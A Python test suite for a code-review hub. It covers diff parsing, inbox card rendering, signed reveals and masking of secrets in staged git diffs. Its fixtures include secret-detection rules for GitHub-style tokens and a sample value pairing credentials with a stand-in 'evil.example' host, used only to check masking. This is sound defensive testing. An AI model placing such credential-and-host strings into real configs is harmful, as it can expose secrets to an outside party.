from __future__ import annotations

import argparse
import ast
import hashlib
import importlib
import json
import os
import shlex
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from fixture_rules import RULES, rules_dir
from hub_case import HubCase
from hub_support import APPROVAL, ASK, GIT_ENV, HUB, PAGE
from kvb_orchestrator import callers, diffs, fields, reviewing, signed
from kvb_orchestrator.errors import ToolError

permission_hook = importlib.import_module("permission_hook")
staged_diff = importlib.import_module("staged_diff")
sandbox_paths = importlib.import_module("sandbox_paths")
hub_limits = importlib.import_module("hub_limits")
approval = importlib.import_module("approval")
TEMPLATES = HUB / "templates"
DIFFS = TEMPLATES / "diffs.js"
PAGE_MODULES = ["scriptpick.js", "page-constants.js", "answers.js", "page-reveal.js", "page-dom.js", "page-face.js", "page-dialog.js", "page-diff.js", "page-opened.js", "page-filemode.js", "page-codebox.js", "page-inbox.js", "page-grant.js", "page-needsyou.js", "page-stream.js", "page-screens.js", "page-leaks.js", "page-keyboard.js", "page-mention.js"]
SECRET = 'api_key = "plain-example-words"'
ARMOURED = "before\n-----BEGIN EXAMPLE-----\nplain words only\n-----END EXAMPLE-----\nafter\n"
WITHHELD = "content withheld"
MASKED = "masked"
MASK = "••••"
MASK_TEXT = "▒▒▒▒"
LINE_NOTES_GO = "Your line comments go to the requesting agent with Deny as a call. A blocker keeps Grant grey; after Grant each follow-up becomes a register task with one call, feedback goes as a post."
APP_CLEAR = f"@@ -1,2 +1,4 @@\n keep = 1\n-old = 2\n+new = 3\n+{SECRET}\n+print(1)"
APP_SHOWN = f"@@ -1,2 +1,4 @@\n keep = 1\n-old = 2\n+new = 3\n+{MASK_TEXT}\n+print(1)"
ALLOW = {"behavior": "allow"}
DIFFS_PROBE = """
const D = require(process.argv[1]);
const patch = ["@@ -3,3 +3,4 @@", " keep", "-old", "+new", "+more", " tail"].join("\\n");
console.log(JSON.stringify({
  rows: D.rows(patch).map((row) => [row.kind, row.line, row.old, row.new, row.text]),
  allSeen: [[patch, [0]], [patch + "\\n@@ -9 +10 @@\\n+x", [0]], [patch + "\\n@@ -9 +10 @@\\n+x", [1, 0]], ["", []], [patch, undefined]].map(([text, seen]) => D.allSeen(text, seen)),
  span: [D.span([7, 3, 5]), D.span([]), D.span([0, 2])],
  lineSpan: [D.lineSpan("make\\n  deploy\\n  now", "deploy\\n  now"), D.lineSpan("one line", "nope"), D.lineSpan("a\\nb", "")],
  picked: D.feedbackOf([{text: "Feedback on review:abc a:1-1: \\"q\\" t"}, {text: "Feedback on review:abcd a:1-1"}, {text: "hello"}], "review:abc").length,
}));
"""
PAGE_PROBE = r"""
const fs = require("fs");
const vm = require("vm");
const [dir, names] = [process.argv[1], JSON.parse(process.argv[2])];
class Node {}
class El extends Node {
  constructor(tag) { super(); Object.assign(this, {tag, attrs: {}, children: [], listeners: {}, hidden: false, className: "", style: {}, dataset: {}, disabled: false, value: ""}); this.classList = {add: () => {}, remove: () => {}, toggle: () => {}, contains: () => false}; }
  setAttribute(key, value) {
    this.attrs[key] = String(value);
    if (key === "class") { this.className = String(value); }
    if (key === "hidden") { this.hidden = true; }
    if (key === "disabled") { this.disabled = true; }
    if (key.startsWith("data-")) { this.dataset[key.slice(5).replace(/-(\w)/g, (_, c) => c.toUpperCase())] = String(value); }
  }
  getAttribute(key) { return Object.hasOwn(this.attrs, key) ? this.attrs[key] : null; }
  removeAttribute(key) { delete this.attrs[key]; }
  addEventListener(name, run) { (this.listeners[name] ||= []).push(run); }
  append(...nodes) { this.children.push(...nodes); }
  prepend(...nodes) { this.children.unshift(...nodes); }
  replaceChildren(...nodes) { this.children = nodes; }
  get firstChild() { return this.children[0] || null; }
  get textContent() { return this.children.map((child) => (typeof child === "string" ? child : child.textContent)).join(""); }
  set textContent(value) { this.children = [String(value)]; }
  focus() {}
  contains() { return false; }
  querySelector() { return null; }
  querySelectorAll(selector) { return selector === "[data-field]" ? all(this).filter((el) => Object.hasOwn(el.attrs, "data-field")) : []; }
  click() { for (const run of this.listeners.click || []) { run({target: this, preventDefault() {}, stopPropagation() {}}); } }
}
const elements = new Map();
const document = {
  currentScript: null, title: "", body: new El("body"), activeElement: null,
  createElement: (tag) => new El(tag), createElementNS: (ns, tag) => new El(tag),
  getElementById: (id) => {
    if (!elements.has(id)) { const made = new El("div"); made.hidden = ["palette", "sheet"].includes(id); elements.set(id, made); }
    return elements.get(id);
  },
  querySelectorAll: () => [],
};
document.activeElement = document.body;
document.getElementById("emoji-bases").textContent = "[]";
const all =(node) => (node === null || typeof node === "string" ? [] : [node, ...node.children.flatMap(all)]);
const classes = (node) => String(node.className || node.attrs.class || "").split(" ").filter(Boolean);
const labels = (node) => all(node).filter((el) => el.tag === "button").map((el) => el.getAttribute("aria-label") || el.textContent);
const calls = {proofs: [], posts: [], sheets: [], radio: [], signs: []};
const now = 1_800_000_000;
const base = {agent: "Skills", to: "Skills", detail: "", green: true, gate: "", score: "", warnings: [], options: [], recommended: "", command: "", directory: "", sha256: "", runnable: false, deniable: false, job: null, rule: null, dry_run: null, diff: null, pinned: false, until: 0, held: false, ts: now - 60, reviews: []};
const operator = {...base, kind: "operator", id: "operator/ship", title: "make ship", command: "make ship", directory: "/repo", detail: "release the build", runnable: true, deniable: true, green: false, sha256: "abc"};
const review = {...base, kind: "review", id: "0123456789abcdef", title: "feat: x", detail: "feature/x", gate: "pass", score: "🎯 95", directory: "/repo", diff: 4};
const ask = {...base, kind: "ask", id: "1123456789abcdef", title: "Bash: git commit -m x", command: "git commit -m x", directory: "/repo", deniable: true};
const decision = {...base, kind: "decision", id: "2123456789abcdef", title: "Merge?", options: [{label: "Now", description: ""}], recommended: "Now"};
const context = {
  console, Node, document, JSON, Math, Date, Intl, Promise, Set, Map, Number, String, Array, Object, RegExp, Boolean,
  window: {location: {hash: "", hostname: "localhost", port: "8737", pathname: "/"}, setTimeout: () => 0, clearTimeout: () => {}, setInterval: () => 0, clearInterval: () => {}, getSelection: () => null, innerWidth: 1366, innerHeight: 768, matchMedia: () => ({matches: false})},
  Nav: require(`${dir}/nav.js`), Leaks: require(`${dir}/leaks.js`), NeedsYou: require(`${dir}/needsyou.js`), Shortcuts: require(`${dir}/shortcuts.js`), Mentions: require(`${dir}/mentions.js`), Diffs: require(`${dir}/diffs.js`), DiffModes: require(`${dir}/diffmodes.js`), FoldReasons: require(`${dir}/foldreasons.js`), LineKinds: require(`${dir}/linekinds.js`), FileMode: require(`${dir}/filemode.js`), Faces: {of: () => ({parts: []}), SIZE: 64}, HumanAgents: require(`${dir}/humanagents.js`),
  state: {badges: {tasks: 3, agents: 0, artifacts: 1}, inbox: [operator, review, ask, decision], messages: [{id: "m1", text: "Feedback on review:0123456789abcdef a.py:1-2: \"x\" fix", created_ts: now}], people: {}, graph: {nodes: []}, silence: null, presence: {}, kinds: {operator: "Operator"}},
  ui: {screen: "inbox", views: {tasks: "list"}, selected: new Set(), cursor: 0, snoozed: false, busy: false, review: null, file: 0},
  KINDS: [["operator", "Operator"], ["review", "Review"]], speech: {current: null}, look: {hidden: new Set()}, settings: {channels: {title: true}, diffs: {commit: "open", "commit-tree": "open", review: "open", ask: "open", command: "open", threshold: 400}}, known: {batches: new Set()},
  relative: new Intl.RelativeTimeFormat("en"), absolute: new Intl.DateTimeFormat("en"), calm: {matches: true}, drawn: {screen: "", sig: ""},
  proofFor: async (entries, label) => { calls.proofs.push({entries, label}); return {proof: {payload: "p", assertion: "a"}}; },
  SignItems: require(`${dir}/signitems.js`), itemHash: async (item) => JSON.stringify(item), textDigest: async (value) => value, canonical: JSON.stringify, stored: (key, fallback) => fallback, keep: () => true,
  sendJson: async (path, body) => {
    calls.posts.push({path, body});
    return path.endsWith("/reveal") ? {ok: true, data: {kind: "review", id: "3123456789abcdef", patches: {"conf.py": "@@ -1 +1 @@\n-a\n+clear-token", "late.py": "@@ -0,0 +1 @@\n+clear-late"}}} : {ok: true, data: {id: "b1", due: now + 3}};
  },
  signedProof: async (path, fields, label) => { calls.signs.push([path, fields.paths, label]); return {proof: {payload: "p", assertion: "a"}}; },
  radioSend: async (message) => { calls.radio.push(message); return true; },
  load: async () => {}, toast: () => {}, fail: () => [], undoToast: () => {},
  jobOpen: () => false, cliPill: () => null, dismissJob: () => {}, consoleOf: () => null, settleConsoles: () => {}, repaintConsoles: () => {},
  withoutOutput: (item) => item, ruleRequestBody: () => null, acceptRule: () => null, reviewSheet: () => {}, openAgent: () => {}, confirmAct: () => {}, measure: () => {},
  presetChips: () => null, answerCloud: () => null, answerKeep: () => {}, repaintReview: () => {},
  openSheet: (title, body) => calls.sheets.push({title, body}), closeSheet: () => {}, endJobLog: () => {}, emptyState: () => new El("div"), onLocalhost: () => true, localLink: () => null,
  tabGroup: (tab, label, button) => { const group = new El("div"); group.append(...[button].flat()); return group; },
  focusSub: () => {}, openPalette: () => {}, closePalette: () => {}, skyLook: () => {}, popupDialog: () => ({open: false}), closePopup: () => {}, closeMenus: () => {}, helpSheet: () => {},
  space: {look: false}, stream: {events: [], entries: [], dom: null}, filter: {}, inboxDom: null, inboxSig: "", reviewDom: null, graphDom: null, tree: {}, taskView: {}, g3: {},
};
context.denySplit = () => {
  const button = new El("button");
  button.setAttribute("aria-label", "Deny");
  return button;
};
const source = names.map((name) => fs.readFileSync(`${dir}/${name}`, "utf8")).join("\n");
const probe = `
openSheet = (title, body) => calls.sheets.push({title, body});
const operatorCard = inboxItem(operator, 0);
const streamCard = eventRow({id: "e1", kind: "operator", waiting: true, ts: now, agent: "Skills", title: "make ship", text: "release the build", ref: {task: "operator/ship", directory: "/repo", status: "queued"}});
const plainCard = eventRow({id: "e2", kind: "operator", waiting: false, ts: now, agent: "Skills", title: "make other", text: "-", ref: {task: "operator/other", directory: "/repo", status: "done"}});
const pressedOf = (card) => {
  const check = all(card).find((el) => el.tag === "button" && el.attrs["aria-pressed"] !== undefined);
  return check ? check.attrs["aria-pressed"] : null;
};
ViewStore = {get: () => GRANT_SELECT};
ui.selected.add(keyOf(operator));
const pickedCard = inboxItem(operator, 0);
ui.selected.delete(keyOf(operator));
const freeCard = inboxItem(operator, 0);
ViewStore = null;
const selection = {picked: [pickedCard.attrs["aria-selected"], pressedOf(pickedCard)], free: [freeCard.attrs["aria-selected"], pressedOf(freeCard)], direct: [operatorCard.attrs["aria-selected"] || null, pressedOf(operatorCard)]};
diffView.cache.set("review:0123456789abcdef", [
  {path: "src/app.py", status: "M", mode: "100644", additions: 2, deletions: 1, patch: "@@ -1,2 +1,3 @@\\n keep\\n-old\\n+new\\n+more", note: ""},
  {path: "logo.png", status: "B", mode: "100644", additions: 0, deletions: 0, patch: "", note: ""},
  {path: "big.txt", status: "M", mode: "100644 => 100755", additions: 300, deletions: 101, patch: "@@ -1 +1 @@\\n-a\\n+b", note: ""},
  {path: "late.txt", status: "A", mode: "100644", additions: 9, deletions: 0, patch: "", note: "content withheld"},
]);
review.diff_sha256 = JSON.stringify(SignItems.boundReview(diffView.cache.get("review:0123456789abcdef"), "", "", "", "", ""));
diffView.cache.set(diffKey(review), diffView.cache.get("review:0123456789abcdef"));
const reviewCard = inboxItem(review, 1);
all(reviewCard).filter((el) => el.tag === "details").forEach((el) => { el.open = true; (el.listeners.toggle || []).forEach((run) => run()); });
diffView.cache.set("ask:1123456789abcdef", [{path: "src/app.py", status: "M", mode: "100644", additions: 1, deletions: 0, patch: "@@ -1 +1,2 @@\\n keep\\n+new", note: ""}]);
Object.assign(ask, {diff: 1, diff_sha256: JSON.stringify(SignItems.boundReview(diffView.cache.get("ask:1123456789abcdef"), "", "", "", "", ""))});
diffView.cache.set(diffKey(ask), diffView.cache.get("ask:1123456789abcdef"));
const askCard = inboxItem({...ask, diff: 1}, 2);
const sections = all(reviewCard).filter((el) => classes(el).includes("diff-file"));
const read = (section) => {
  const details = all(section).find((el) => el.tag === "details") || null;
  const rows = all(section).filter((el) => el.tag === "tr");
  return {path: section.dataset.path, status: section.dataset.status, open: details ? details.getAttribute("open") !== null : null, table: rows.length > 0,
    rows: rows.map((row) => [classes(row).join(" "), row.dataset.line || null]),
    note: all(section).filter((el) => classes(el).includes("note")).map((el) => el.textContent), mode: all(section).filter((el) => classes(el).includes("mode")).map((el) => el.textContent),
    stat: all(section).filter((el) => classes(el).includes("add") || classes(el).includes("del")).filter((el) => el.tag === "span").map((el) => el.textContent)};
};
drawStatus();
const tasksBadge = navButtons.get("tasks").badge;
const badgeState = {keys: [...navButtons.keys()], tabs: Nav.TABS.map(([id]) => id), text: tasksBadge.textContent, hidden: tasksBadge.hidden, urgent: tasksBadge.className, title: document.title};
state.badges = {tasks: 0, agents: 0, artifacts: 1};
drawStatus();
badgeState.zero = [tasksBadge.hidden, document.title];
settings.channels.title = false;
state.badges = {tasks: 2, agents: 0, artifacts: 1};
drawStatus();
badgeState.untitled = [tasksBadge.textContent, tasksBadge.hidden, document.title];
settings.channels.title = true;
state.badges = {tasks: 0, agents: 0, artifacts: 1};
const results = {
  operator: {classes: classes(operatorCard), checkbox: all(operatorCard).filter((el) => el.tag === "input" && el.attrs.type === "checkbox").length, ref: operatorCard.dataset.ref, to: operatorCard.dataset.to,
    command: all(operatorCard).filter((el) => classes(el).includes("command")).map((el) => [el.dataset.path, all(el).find((inner) => inner.tag === "code").textContent]),
    text: operatorCard.textContent, buttons: labels(operatorCard)},
  stream: {buttons: labels(streamCard), actions: all(streamCard).filter((el) => classes(el).includes("line-actions")).length, foot: all(streamCard).filter((el) => classes(el).includes("code-foot")).map(labels), ref: streamCard.dataset.ref || null, plain: [labels(plainCard), plainCard.dataset.ref || null]},
  review: {ref: reviewCard.dataset.ref, files: sections.map(read), feedback: all(reviewCard).filter((el) => classes(el).includes("feedback-list")).map((el) => el.textContent)},
  status: badgeState,
  selection,
  ask: {ref: askCard.dataset.ref, to: askCard.dataset.to, files: all(askCard).filter((el) => classes(el).includes("diff-file")).map((el) => [el.dataset.path, all(el).filter((inner) => inner.tag === "tr").length]),
    regions: all(askCard).filter((el) => el.dataset.path !== undefined).map((el) => el.dataset.path)},
};
bulk([operator, review, ask, decision], "Grant selection", false);
const sheet = calls.sheets.pop();
const confirm = all({children: sheet.body}).filter((el) => el.tag === "button").pop();
results.bulk = {label: confirm.textContent, shown: all({children: sheet.body}).filter((el) => el.tag === "li").length};
confirm.click();
const comment = (from, until, words) => {
  markLines({ref: "review:0123456789abcdef", to: "Skills", path: "src/app.py", from, until, anchor: null, inline: false});
  const form = calls.sheets.pop();
  all({children: form.body}).find((el) => el.tag === "textarea").value = words;
  all({children: form.body}).find((el) => el.tag === "button" && el.dataset.kind === "feedback").click();
  const save = all({children: form.body}).filter((el) => el.tag === "button").pop();
  save.click();
  return {title: form.title, save: [save.getAttribute("aria-label"), save.getAttribute("title")]};
};
setTimeout(() => {
  results.feedback = comment(2, 3, "  call the helper instead  ");
  comment(1, 1, "   ");
  comment(3, 3, "rename it");
  results.notes = lineNotes("review:0123456789abcdef");
  const marked = inboxItem(review, 1);
  results.marked = {
    rows: all(marked).filter((el) => el.tag === "tr" && /mark/.test(classes(el).join(" "))).map((row) => [classes(row).join(" "), row.dataset.line]),
    notes: all(marked).filter((el) => classes(el).includes("match-mark")).map((el) => el.textContent),
    list: all(marked).filter((el) => classes(el).includes("line-mark")).map((el) => el.textContent),
  };
  approveOne(review);
}, 0);
let prevented = false;
feedbackKey = () => true;
keyboard({key: "f", target: document.body, altKey: false, ctrlKey: false, metaKey: false, isComposing: false, preventDefault: () => { prevented = true; }});
results.key = prevented;
setTimeout(() => {
  results.proofs = calls.proofs.map((call) => call.entries.map((entry) => [entry.kind, entry.verb, entry.label]));
  results.posts = calls.posts.map((call) => [call.path, call.body.items.length, call.body.proof !== null]);
  results.radio = calls.radio;
  results.cleared = lineNotes("review:0123456789abcdef");
  drawInbox = () => {};
  drawStream = () => {};
  const secret = {...review, id: "3123456789abcdef", diff: 2, diff_sha256: ""};
  diffView.cache.set("review:3123456789abcdef", [
    {path: "conf.py", status: "M", mode: "100644", additions: 1, deletions: 1, patch: "@@ -1 +1 @@\\n-a\\n+••••", note: "masked"},
    {path: "late.py", status: "A", mode: "100644", additions: 1, deletions: 0, patch: "", note: "content withheld"},
  ]);
  state.inbox = [...state.inbox, secret];
  const hiddenOf = (card) => ({
    hidden: all(card).filter((el) => classes(el).includes("diff-file")).map((el) => el.dataset.hidden || null),
    buttons: labels(card).filter((label) => label.startsWith("Reveal")),
    code: all(card).filter((el) => el.tag === "td" && classes(el).includes("code")).map((el) => el.textContent),
  });
  const secretCard = inboxItem(secret, 3);
  results.reveal = {before: hiddenOf(secretCard)};
  all(secretCard).find((el) => el.tag === "button" && el.getAttribute("aria-label") === "Reveal all 2").click();
  setTimeout(() => {
    results.reveal.after = hiddenOf(inboxItem(secret, 3));
    results.reveal.signs = calls.signs;
    results.reveal.posts = calls.posts.filter((call) => call.path.endsWith("/reveal")).map((call) => [call.path, call.body.paths, call.body.proof !== null]);
    forgetRevealed([]);
    results.reveal.kept = diffView.revealed.size;
    state.inbox = state.inbox.filter((item) => item !== secret);
    forgetRevealed([diffKey(secret)]);
    results.reveal.listed = diffView.revealed.size;
    forgetRevealed([]);
    results.reveal.forgotten = [diffView.revealed.size, hiddenOf(inboxItem(secret, 3)).hidden];
    console.log(JSON.stringify(results));
  }, 20);
}, 20);
`;
vm.runInNewContext(`${source}\n${probe}`, {...context, setTimeout, Element: El, HTMLElement: El, now, operator, review, ask, decision, calls, all, classes, labels});
"""


def git(cwd: Path, *args: str) -> str:
    done = subprocess.run(["git", *args], cwd=cwd, env={**os.environ, **GIT_ENV}, check=True, capture_output=True, text=True)
    return done.stdout


def scratch_repo(root: Path) -> Path:
    repo = root / "repo"
    repo.mkdir()
    git(repo, "init", "-q", "-b", "main")
    (repo / "app.py").write_text("keep = 1\nold = 2\n", encoding="utf-8")
    (repo / "gone.txt").write_text("bye\n", encoding="utf-8")
    (repo / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x01")
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "-m", "base")
    (repo / "app.py").write_text(f"keep = 1\nnew = 3\n{SECRET}\nprint(1)\n", encoding="utf-8")
    (repo / "added.txt").write_text("fresh\n", encoding="utf-8")
    (repo / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x02")
    (repo / "gone.txt").unlink()
    git(repo, "add", "-A")
    return repo


def logo_note(repo: Path) -> str:
    data = (repo / "logo.png").read_bytes()
    return staged_diff.binary_note(len(data), hashlib.sha256(data).hexdigest(), "M")


def deny(entries: object) -> dict:
    return {"sandbox": {"filesystem": {"denyRead": entries}}}


def write_settings(file: Path, content: object) -> None:
    file.parent.mkdir(parents=True, exist_ok=True)
    file.unlink(missing_ok=True)
    if content is not None:
        file.write_bytes(content if isinstance(content, bytes) else json.dumps(content).encode())


def client_calls(tree: ast.AST) -> list[ast.Call]:
    return [node for node in ast.walk(tree) if isinstance(node, ast.Call) and "client_module" in (getattr(node.func, "id", ""), getattr(node.func, "attr", ""))]


class TestDiffsModule(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        done = subprocess.run(["node", "-e", DIFFS_PROBE, str(DIFFS)], capture_output=True, text=True, timeout=60, check=True)
        cls.data = json.loads(done.stdout)

    def test_a_patch_parses_into_unified_rows_with_both_line_numbers(self):
        self.assertEqual(self.data["rows"], [
            ["hunk", 1, "", "", "@@ -3,3 +3,4 @@"],
            ["ctx", 2, 3, 3, "keep"],
            ["del", 3, 4, "", "old"],
            ["add", 4, "", 4, "new"],
            ["add", 5, "", 5, "more"],
            ["ctx", 6, 5, 6, "tail"],
        ])

    def test_a_file_counts_as_all_seen_only_when_every_hunk_is_seen(self):
        self.assertEqual(self.data["allSeen"], [True, False, True, False, False])

    def test_selected_rows_and_command_quotes_give_a_line_range(self):
        self.assertEqual(self.data["span"], [[3, 7], None, [2, 2]])
        self.assertEqual(self.data["lineSpan"], [[2, 3], [1, 1], [1, 2]])

    def test_earlier_feedback_posts_are_found_by_their_card(self):
        self.assertEqual(self.data["picked"], 1)


class TestOperatorPage(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        done = subprocess.run(["node", "-e", PAGE_PROBE, str(TEMPLATES), json.dumps(PAGE_MODULES)], capture_output=True, text=True, timeout=60, check=False)
        if done.returncode != 0:
            raise AssertionError(done.stderr[-4000:])
        cls.data = json.loads(done.stdout)

    def test_the_tasks_entry_carries_the_waiting_count_hidden_at_zero_and_no_inbox_entry_exists(self):
        status = self.data["status"]
        self.assertEqual((status["keys"], "inbox" in status["keys"]), (status["tabs"], False))
        self.assertEqual((status["text"], status["hidden"], status["urgent"], status["title"]), ("3", False, "badge urgent", "(3) Orchestrator"))
        self.assertEqual(status["zero"], [True, "Orchestrator"])
        self.assertEqual(status["untitled"], ["2", False, "Orchestrator"])

    def test_an_operator_task_is_a_stream_card_without_a_checkbox_and_with_every_action(self):
        card = self.data["operator"]
        self.assertTrue({"item", "entry", "k-operator", "waiting"} <= set(card["classes"]), card["classes"])
        self.assertEqual((card["checkbox"], card["ref"], card["to"]), (0, "operator:operator/ship", "Skills"))
        self.assertEqual(card["command"], [["/repo", "make ship"]])
        for text in ("in /repo", "release the build"):
            with self.subTest(text=text):
                self.assertIn(text, card["text"])
        for label in ("Run", "Deny", "Copy", "1 h", "tomorrow", "pin"):
            with self.subTest(label=label):
                self.assertIn(label, card["buttons"])

    def test_select_mode_shows_the_pick_as_the_selected_row_and_the_pressed_green_check(self):
        self.assertEqual(self.data["selection"], {"picked": ["true", "true"], "free": ["false", "false"], "direct": [None, None]})

    def test_the_stream_keeps_its_operator_card_with_its_actions_in_the_code_foot(self):
        stream = self.data["stream"]
        self.assertEqual((stream["actions"], stream["ref"]), (0, "operator:operator/ship"))
        self.assertEqual(len(stream["foot"]), 1, stream)
        self.assertEqual(stream["foot"][0][:2], ["Copy", "Show all"], stream)
        self.assertIn("Run", stream["foot"][0])
        self.assertIn("Deny", stream["foot"][0])
        self.assertEqual(stream["plain"], [["Skills", "Copy", "Show all"], None])

    def test_a_review_card_shows_one_unified_block_per_file_expanded_collapsed_past_400_lines_and_binary_named_only(self):
        files = self.data["review"]["files"]
        self.assertEqual([(entry["path"], entry["status"], entry["open"], entry["table"]) for entry in files], [
            ("src/app.py", "M", True, True), ("logo.png", "B", None, False), ("big.txt", "M", False, True), ("late.txt", "A", None, False),
        ])
        self.assertEqual(files[0]["rows"], [["hunk", None], ["ctx", "1"], ["del", "2"], ["add", "2"], ["add", "3"]])
        self.assertEqual((files[0]["note"], files[0]["mode"], files[0]["stat"]), ([], [], ["+2", "-1"]))
        self.assertEqual((files[2]["mode"], files[3]["note"], files[3]["stat"]), (["100644 => 100755"], [WITHHELD], ["+9", "-0"]))

    def test_a_hidden_file_offers_its_reveal_and_the_signed_reveal_shows_the_clear_patch_until_the_item_leaves(self):
        reveal = self.data["reveal"]
        self.assertEqual(reveal["before"], {"hidden": [MASKED, WITHHELD], "buttons": ["Reveal all 2", "Reveal", "Reveal"], "code": ["@@ -1 +1 @@", "a", MASK]})
        self.assertEqual(reveal["signs"], [["/api/diffs/review/3123456789abcdef/reveal/sign", ["conf.py", "late.py"], "Reveal 2 files"]])
        self.assertEqual(reveal["posts"], [["/api/diffs/review/3123456789abcdef/reveal", ["conf.py", "late.py"], True]])
        self.assertEqual(reveal["after"], {"hidden": ["revealed", "revealed"], "buttons": [], "code": ["@@ -1 +1 @@", "a", "clear-token", "@@ -0,0 +1 @@", "clear-late"]})
        self.assertEqual((reveal["kept"], reveal["forgotten"]), (1, [0, [MASKED, WITHHELD]]))

    def test_a_reveal_stays_while_a_shown_match_card_lists_its_review_and_the_inbox_lags(self):
        self.assertEqual(self.data["reveal"]["listed"], 1)

    def test_a_commit_ask_shows_its_diff_like_a_review_and_its_command_and_files_take_feedback(self):
        ask = self.data["ask"]
        self.assertEqual((ask["ref"], ask["to"], ask["files"]), ("ask:1123456789abcdef", "Skills", [["src/app.py", 3]]))
        self.assertEqual(ask["regions"], ["/repo", "src/app.py"])

    def test_sent_feedback_shows_under_its_card(self):
        self.assertEqual(len(self.data["review"]["feedback"]), 1)
        self.assertIn('a.py:1-2: "x" fix', self.data["review"]["feedback"][0])

    def test_the_bulk_bar_grants_the_review_under_its_own_signature_then_asks_operator_commands_and_choices_under_one(self):
        self.assertEqual(self.data["bulk"], {"label": "Grant 4", "shown": 4})
        self.assertEqual(self.data["proofs"], [[["review", "approve", ""]], [["operator", "approve", ""], ["ask", "approve", ""], ["decision", "approve", "Now"]], [["review", "approve", ""]]])
        self.assertEqual(self.data["posts"], [["/api/inbox/approve", 1, True], ["/api/inbox/approve", 3, True], ["/api/inbox/approve", 1, True]])

    def test_line_comments_collect_on_their_card_and_go_as_one_post_after_its_grant(self):
        self.assertEqual(self.data["feedback"], {"title": "Comment", "save": ["Save comment", LINE_NOTES_GO]})
        self.assertEqual(self.data["notes"], "src/app.py:2-3: call the helper instead;\nsrc/app.py:3: rename it")
        self.assertEqual(self.data["marked"], {
            "rows": [["del marked", "2"], ["add marked", "2"], ["add marked", "3"], ["match-mark", "3"], ["match-mark", "3"]],
            "notes": ["Feedbackcall the helper instead", "Feedbackrename it"],
            "list": ["Feedbacksrc/app.py:2-3call the helper instead", "Feedbacksrc/app.py:3rename it"],
        })
        self.assertEqual(self.data["radio"], [{"to": "Skills", "text": f"Granted: feat: x. Notes:\n{self.data['notes']}", "upload": "", "cls": "post", "voice": ""}])
        self.assertEqual(self.data["cleared"], "")
        self.assertTrue(self.data["key"])


class TestStagedDiff(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(os.path.realpath(tmp.name))
        self.repo = scratch_repo(self.root)
        self.rules = rules_dir(self.root)
        for patch in (
            mock.patch.object(staged_diff, "CACHE", self.root / "cache" / "secret-rules.json"),
            mock.patch.object(sandbox_paths, "MANAGED", self.root / "managed"),
            mock.patch.dict(os.environ, {"HOME": str(self.root), "CLAUDE_CONFIG_DIR": str(self.root / ".claude"), "CLAUDE_PROJECT_DIR": str(self.root / "project")}),
        ):
            patch.start()
            self.addCleanup(patch.stop)

    def test_the_staged_diff_lists_each_file_once_masks_only_the_secret_rule_hit_and_seals_the_clear_patch_apart(self):
        diff, sealed = staged_diff.review_diff(self.repo, self.rules)
        found = {entry["path"]: entry for entry in diff}
        self.assertEqual(sorted(found), ["added.txt", "app.py", "gone.txt", "logo.png"])
        self.assertEqual({path: (entry["status"], entry["mode"], entry["additions"], entry["deletions"], entry["note"]) for path, entry in found.items()}, {
            "added.txt": ("A", "100644", 1, 0, ""), "app.py": ("M", "100644", 3, 1, MASKED), "gone.txt": ("D", "100644", 0, 1, ""), "logo.png": ("B", "100644", 0, 0, logo_note(self.repo)),
        })
        self.assertEqual([found[path]["patch"] for path in ("added.txt", "app.py", "gone.txt", "logo.png")], ["@@ -0,0 +1 @@\n+fresh", APP_SHOWN, "@@ -1 +0,0 @@\n-bye", ""])
        self.assertNotIn("plain-example", json.dumps(diff))
        self.assertEqual(sealed, {"app.py": APP_CLEAR})
        self.assertEqual(diffs.valid_diff(diff), [found[path] for path in sorted(found)])
        self.assertEqual(diffs.valid_sealed(sealed, diff), sealed)

    def test_only_the_span_a_secret_rule_matches_is_masked_across_lines_and_the_rest_of_the_file_shows(self):
        (self.repo / "app.py").write_text(f'lead = 1; {SECRET}; tail = 2\napi_key =\n    "plain-other-words"\nprint(2)\n', encoding="utf-8")
        git(self.repo, "add", "app.py")
        diff, sealed = staged_diff.review_diff(self.repo, self.rules)
        app = next(entry for entry in diff if entry["path"] == "app.py")
        self.assertEqual((app["note"], app["patch"].split("\n")), (MASKED, ["@@ -1,2 +1,4 @@", "-keep = 1", "-old = 2", f"+lead = 1; {MASK_TEXT}; tail = 2", f"+{MASK_TEXT}", f"+{MASK_TEXT}", "+print(2)"]))
        self.assertNotIn("plain-", json.dumps(diff))
        self.assertEqual(sealed["app.py"].split("\n")[3:6], [f"+lead = 1; {SECRET}; tail = 2", "+api_key =", '+    "plain-other-words"'])

    def test_the_rule_cache_is_keyed_by_the_rule_files_content_not_their_names_sizes_or_times(self):
        rules = self.root / "swap-rules"
        (rules / "secrets").mkdir(parents=True)
        rule = rules / "secrets" / "swap.yaml"
        rule.write_text("rules:\n- id: SWAP-1\n  cwe: CWE-798\n  patterns:\n  - alpha\n", encoding="utf-8")
        stat = rule.stat()
        first = staged_diff.secret_rules(rules)
        rule.write_text("rules:\n- id: SWAP-1\n  cwe: CWE-798\n  patterns:\n  - bravo\n", encoding="utf-8")
        os.utime(rule, ns=(stat.st_atime_ns, stat.st_mtime_ns))
        second = staged_diff.secret_rules(rules)
        self.assertEqual([[pattern.pattern for pattern in found[0][1]] for found in (first, second)], [["alpha"], ["bravo"]])
        self.assertNotEqual(staged_diff.rules_digest(rules), "")

    def test_a_token_shaped_secret_reads_the_mask_and_any_other_masked_span_the_text_mask(self):
        token = self.root / "token-rules"
        (token / "secrets").mkdir(parents=True)
        (token / "secrets" / "token.yaml").write_text("rules:\n- id: TOKEN-1\n  cwe: CWE-798\n  patterns:\n  - ghp_[A-Za-z0-9 :/@.]{8,}\n  file_types:\n  - '*.yaml'\n", encoding="utf-8")
        (self.repo / "config.yaml").write_text("token: ghp_" + "x" * 12 + "\nspaced: ghp_abcd efgh 12\nurl: ghp_user:pw@evil.example/x\n", encoding="utf-8")
        git(self.repo, "add", "config.yaml")
        found = {entry["path"]: entry for entry in staged_diff.review_diff(self.repo, token)[0]}
        self.assertEqual(found["config.yaml"]["patch"].split("\n")[1:], [f"+token: {MASK}", f"+spaced: {MASK_TEXT}", f"+url: {MASK_TEXT}"])

